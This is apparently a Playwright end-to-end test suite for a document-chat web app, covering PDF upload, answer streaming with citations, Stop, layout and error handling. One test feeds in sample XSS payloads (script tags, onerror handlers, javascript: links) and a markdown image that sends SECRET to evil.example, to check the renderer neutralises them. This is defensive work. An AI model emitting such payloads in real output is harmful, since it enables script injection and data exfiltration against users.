import { expect, test, type Page } from '@playwright/test';
import { account, signIn } from './support/accounts';
import { pdfWithText, sse } from './support/pdf';

// The path a person takes: sign in, upload a document, watch it become ready, ask a question, read the answer with its sources (spec 8).
//
// What runs where:
//  - Upload up to "waiting for the worker", the chat screen (streaming, citations, Stop, discard on error) and the safe rendering of what
//    a model might write run against any stack that has the API: the chat answer is a scripted event stream here, so the CLIENT is
//    tested deterministically and offline.
//  - E2E_STACK=full (CI, docker compose): the document must really become Ready (RabbitMQ, the worker, Qdrant, the embedding model).
//  - E2E_REAL_LLM=1 (a Gemini key in the stack): a real question gets a real, cited answer from the uploaded document.

const FULL_STACK = process.env['E2E_STACK'] === 'full';
const REAL_LLM = process.env['E2E_REAL_LLM'] === '1';

const GUID = '8f14e45f-ceea-467a-9575-1e6a1c0a5d01';
const stamp = Date.now().toString(36);

async function openFolder(page: Page, name: string): Promise<void> {
  await page.getByRole('link', { name: 'Folders' }).click();
  await page.getByRole('link', { name }).click();
  await expect(page.getByRole('heading', { name })).toBeVisible();
}

async function upload(page: Page, fileName: string, lines: string[]): Promise<void> {
  await page
    .locator('input[type=file]')
    .setInputFiles({ name: fileName, mimeType: 'application/pdf', buffer: pdfWithText(lines) });
}

test.describe('documents', () => {
  test('a Manager uploads a PDF, sees it arrive, and (full stack) watches it become ready, then deletes it', async ({
    page,
  }) => {
    const fileName = `e2e-leave-policy-${stamp}.pdf`;
    await signIn(page, account('manager'));
    await openFolder(page, 'Public Circulars');

    await upload(page, fileName, [
      'Leave policy',
      'Employees get 24 days of paid leave each year.',
    ]);

    const row = page.getByRole('row', { name: new RegExp(fileName) });
    await expect(row).toBeVisible();
    await expect(page.getByRole('list', { name: 'Uploads' })).toContainText('Uploaded');

    if (FULL_STACK) {
      // Live status without a reload: Waiting -> Processing -> Ready as the worker gets to it.
      await expect(row).toContainText('Ready', { timeout: 180_000 });
      await expect(row).not.toContainText('Waiting to be processed');
    } else {
      await expect(row).toContainText(/Waiting to be processed|Processing|Ready/);
    }

    await row.getByRole('button', { name: `Delete ${fileName}` }).click();
    await page.getByRole('button', { name: 'Delete', exact: true }).click();
    await expect(page.getByRole('row', { name: new RegExp(fileName) })).toHaveCount(0);
  });

  test('refuses a file that is not a PDF before sending it, naming the file as text', async ({
    page,
  }) => {
    await signIn(page, account('manager'));
    await openFolder(page, 'Public Circulars');

    await page.locator('input[type=file]').setInputFiles({
      name: '<b>notes</b>.txt',
      mimeType: 'text/plain',
      buffer: Buffer.from('hello'),
    });

    await expect(page.getByRole('alert')).toContainText('“<b>notes</b>.txt” is not a PDF.');
    await expect(page.locator('app-upload-panel b')).toHaveCount(0);
  });
});

test.describe('chat', () => {
  /** Answers the question with a scripted event stream. The chat itself (creating it, listing it) is the real API. */
  async function scriptAnswer(page: Page, body: string, delayMs = 0): Promise<void> {
    await page.route('**/api/chats/*/messages', async (route) => {
      if (route.request().method() !== 'POST') {
        await route.fallback();
        return;
      }

      if (delayMs > 0) {
        await new Promise((resolve) => setTimeout(resolve, delayMs));
      }

      try {
        await route.fulfill({
          status: 200,
          headers: {
            'content-type': 'text/event-stream; charset=utf-8',
            'cache-control': 'no-store',
          },
          body,
        });
      } catch {
        // the page aborted the request while this answer was still being "generated" (the Stop test): nothing to deliver to
      }
    });
  }

  const ask = async (page: Page, question: string): Promise<void> => {
    await page.getByLabel('Ask a question about your documents').fill(question);
    await page.getByRole('button', { name: 'Send the question' }).click();
  };

  test.skip(REAL_LLM, 'a real model answers in the other test; a scripted answer would hide it');

  test('shows the answer with its sources listed under it, without the [n] markers', async ({
    page,
  }) => {
    await scriptAnswer(
      page,
      sse('meta', { intent: 'document_question', model: 'scripted', templateVersion: 'qa.v1' }) +
        sse('token', { text: 'Employees get **24 days** ' }) +
        sse('token', { text: 'of paid leave [1], and a claim nobody sourced [7].' }) +
        sse('citations', {
          citations: [{ n: 1, documentId: GUID, fileName: 'Leave policy.pdf', page: 3 }],
        }) +
        sse('done', {
          tokensIn: 40,
          tokensOut: 20,
          fallbackUsed: false,
          guardrailFlags: [],
          messageId: GUID,
        }),
    );
    await signIn(page, account('viewer'));

    await ask(page, 'How many days of paid leave do I get?');

    await expect(page.getByText('24 days')).toBeVisible();
    await expect(page.getByRole('list', { name: 'Sources' })).toContainText(
      'Leave policy.pdf, page 3',
    );
    await expect(page.getByRole('button', { name: 'Source 1' })).toHaveCount(0); // no marker buttons any more
    await expect(page.getByText('of paid leave,')).toBeVisible(); // the sourced marker is gone from the sentence
    await expect(page.getByText('a claim nobody sourced [7]')).toBeVisible(); // not a source the server sent: still readable text
    await expect(page).toHaveURL(/\/chat\/[0-9a-f-]{36}$/); // the new chat got its own address, and the answer stayed
  });

  test('does not run what a model might write: images, scripts, event handlers and unsafe links (A9, in a real browser)', async ({
    page,
  }) => {
    await scriptAnswer(
      page,
      sse('meta', { intent: 'document_question', model: 'scripted', templateVersion: 'qa.v1' }) +
        sse('token', {
          text:
            'Totals: <img src=x onerror="window.__pwned=true"> ![x](https://evil.example/p.png?d=SECRET)\n\n' +
            '<script>window.__pwned=true</script>\n\n' +
            '[bad](javascript:window.__pwned=true) [also bad](//evil.example/x) [good](https://example.com/policy)\n\n' +
            '| Type | Days |\n|---|---|\n| Casual | 12 |\n',
        }) +
        sse('citations', { citations: [] }) +
        sse('done', {
          tokensIn: 1,
          tokensOut: 1,
          fallbackUsed: false,
          guardrailFlags: [],
          messageId: GUID,
        }),
    );
    await signIn(page, account('viewer'));

    await ask(page, 'Show me a table');

    const answer = page.locator('app-message-list .assistant app-markdown');
    await expect(answer.getByRole('cell', { name: 'Casual' })).toBeVisible(); // a table is rendered
    await expect(answer.locator('img, script, svg, iframe, form, style')).toHaveCount(0);
    const links = await answer
      .locator('a')
      .evaluateAll((anchors) =>
        anchors.map((a) => [
          a.getAttribute('href'),
          a.getAttribute('rel'),
          a.getAttribute('target'),
        ]),
      );
    expect(links).toEqual([['https://example.com/policy', 'noopener noreferrer', '_blank']]);
    expect(
      await page.evaluate(() => (window as unknown as Record<string, unknown>)['__pwned']),
    ).toBeUndefined();
    expect(
      await page.evaluate(() => document.querySelectorAll('[onerror], [onclick], [onload]').length),
    ).toBe(0);
  });

  test('Stop ends the answer and says the partial answer was not saved', async ({ page }) => {
    await scriptAnswer(
      page,
      sse('token', { text: 'never shown' }) +
        sse('done', { tokensIn: 1, tokensOut: 1, fallbackUsed: false }),
      8_000,
    );
    await signIn(page, account('viewer'));

    await ask(page, 'A slow question');
    await expect(page.getByText('Thinking…')).toBeVisible();
    await expect(page.locator('app-message-list app-thinking-orb canvas')).toBeVisible();
    await page.getByRole('button', { name: 'Stop generating the answer' }).click();

    await expect(page.getByText('Stopped. This partial answer was not saved.')).toBeVisible();
    await expect(page.getByRole('button', { name: 'Send the question' })).toBeVisible();
    await expect(page.getByText('never shown')).toHaveCount(0);
  });

  test('on a phone-sized screen the list of chats is a drawer that starts closed, and resizing the window does not leave it over the conversation', async ({
    page,
  }) => {
    await page.setViewportSize({ width: 390, height: 780 });
    await signIn(page, account('viewer'));
    const toggle = page.getByRole('button', { name: 'Show or hide your chats' });
    const newChat = page.getByRole('link', { name: 'New chat', exact: true }); // chat titles may also begin with these words

    await expect(toggle).toHaveAttribute('aria-expanded', 'false');
    await expect(newChat).toBeHidden();
    await expect(page.getByLabel('Ask a question about your documents')).toBeVisible();

    await toggle.click();
    await expect(newChat).toBeVisible();

    await page.setViewportSize({ width: 1280, height: 800 }); // a wide window: the list sits beside the conversation
    await expect(toggle).toHaveAttribute('aria-expanded', 'true');
    await expect(newChat).toBeVisible();

    await page.setViewportSize({ width: 390, height: 780 }); // and narrow again: out of the way
    await expect(toggle).toHaveAttribute('aria-expanded', 'false');
    await expect(newChat).toBeHidden();
  });

  test('keeps the question box on screen, and the list of chats scrolling inside its column, however many chats there are', async ({
    page,
  }) => {
    const chats = Array.from({ length: 40 }, (_, i) => ({
      id: `00000000-0000-4000-8000-${String(i).padStart(12, '0')}`,
      title: `Chat number ${i + 1}`,
      createdAt: '2026-11-17T10:00:00Z',
      updatedAt: '2026-11-17T10:00:00Z',
    }));
    await page.route(
      (url) => url.pathname === '/api/chats',
      (route) =>
        route.request().method() === 'GET'
          ? route.fulfill({
              json: { items: chats, page: 1, pageSize: 50, totalCount: chats.length },
            })
          : route.fallback(),
    );
    await signIn(page, account('viewer'));

    const list = page.getByRole('list', { name: 'Chats' });
    await expect(list.getByRole('listitem')).toHaveCount(40);
    // A grid row that sized itself to this list used to push the question box out of the window, where nothing could scroll it back.
    await expect(page.getByLabel('Ask a question about your documents')).toBeInViewport();
    await expect(page.getByRole('button', { name: 'Send the question' })).toBeInViewport();
    expect(await list.evaluate((ul) => ul.scrollHeight > ul.clientHeight)).toBe(true); // the list scrolls in its own column
    expect(
      await page.evaluate(() => document.documentElement.scrollHeight <= window.innerHeight + 1),
    ).toBe(true); // and the page itself does not
  });

  test('discards a streamed answer when the server says it was blocked, and says why', async ({
    page,
  }) => {
    await scriptAnswer(
      page,
      sse('token', { text: 'The HR folder contains SECRET salaries' }) +
        sse('error', { code: 'permission_leak_blocked', message: 'ignored' }),
    );
    await signIn(page, account('viewer'));

    await ask(page, 'Tell me about the HR folder');

    await expect(page.getByRole('alert')).toContainText('held back');
    await expect(page.getByText('SECRET')).toHaveCount(0);
  });

  test('puts the question back in the box when the server refuses it before answering', async ({
    page,
  }) => {
    await page.route('**/api/chats/*/messages', (route) =>
      route.request().method() === 'POST'
        ? route.fulfill({
            status: 429,
            headers: { 'content-type': 'application/problem+json', 'retry-after': '9' },
            body: JSON.stringify({ code: 'Chat.RateLimited', detail: 'Slow down.' }),
          })
        : route.fallback(),
    );
    await signIn(page, account('viewer'));

    await ask(page, 'My important question');

    await expect(page.getByRole('alert')).toContainText('try again in 9 seconds');
    await expect(page.getByLabel('Ask a question about your documents')).toHaveValue(
      'My important question',
    );
  });
});

test.describe('chat with a real model', () => {
  test.skip(
    !REAL_LLM || !FULL_STACK,
    'needs the full stack and a model key (E2E_STACK=full and E2E_REAL_LLM=1)',
  );

  test('answers from the uploaded document and cites it by name and page', async ({ page }) => {
    const fileName = `e2e-real-${stamp}.pdf`;
    await signIn(page, account('manager'));
    await openFolder(page, 'Public Circulars');
    await upload(page, fileName, [
      'Staff handbook',
      'Employees get 24 days of paid leave each year.',
    ]);
    await expect(page.getByRole('row', { name: new RegExp(fileName) })).toContainText('Ready', {
      timeout: 180_000,
    });

    await page.getByRole('link', { name: 'Chat' }).click();
    await page
      .getByLabel('Ask a question about your documents')
      .fill('How many days of paid leave do employees get each year?');
    await page.getByRole('button', { name: 'Send the question' }).click();

    await expect(page.getByText('24')).toBeVisible({ timeout: 120_000 });
    // The sources are listed under the answer; the [n] markers are not shown (ADR-023) and are not buttons any more.
    await expect(page.getByRole('list', { name: 'Sources' })).toContainText(fileName);
    await expect(page.getByRole('button', { name: 'Source 1' })).toHaveCount(0);
    await expect(page.locator('.assistant app-markdown')).not.toContainText(/\[\d{1,3}\]/);

    await openFolder(page, 'Public Circulars');
    await page
      .getByRole('row', { name: new RegExp(fileName) })
      .getByRole('button', { name: `Delete ${fileName}` })
      .click();
    await page.getByRole('button', { name: 'Delete', exact: true }).click();
  });
});
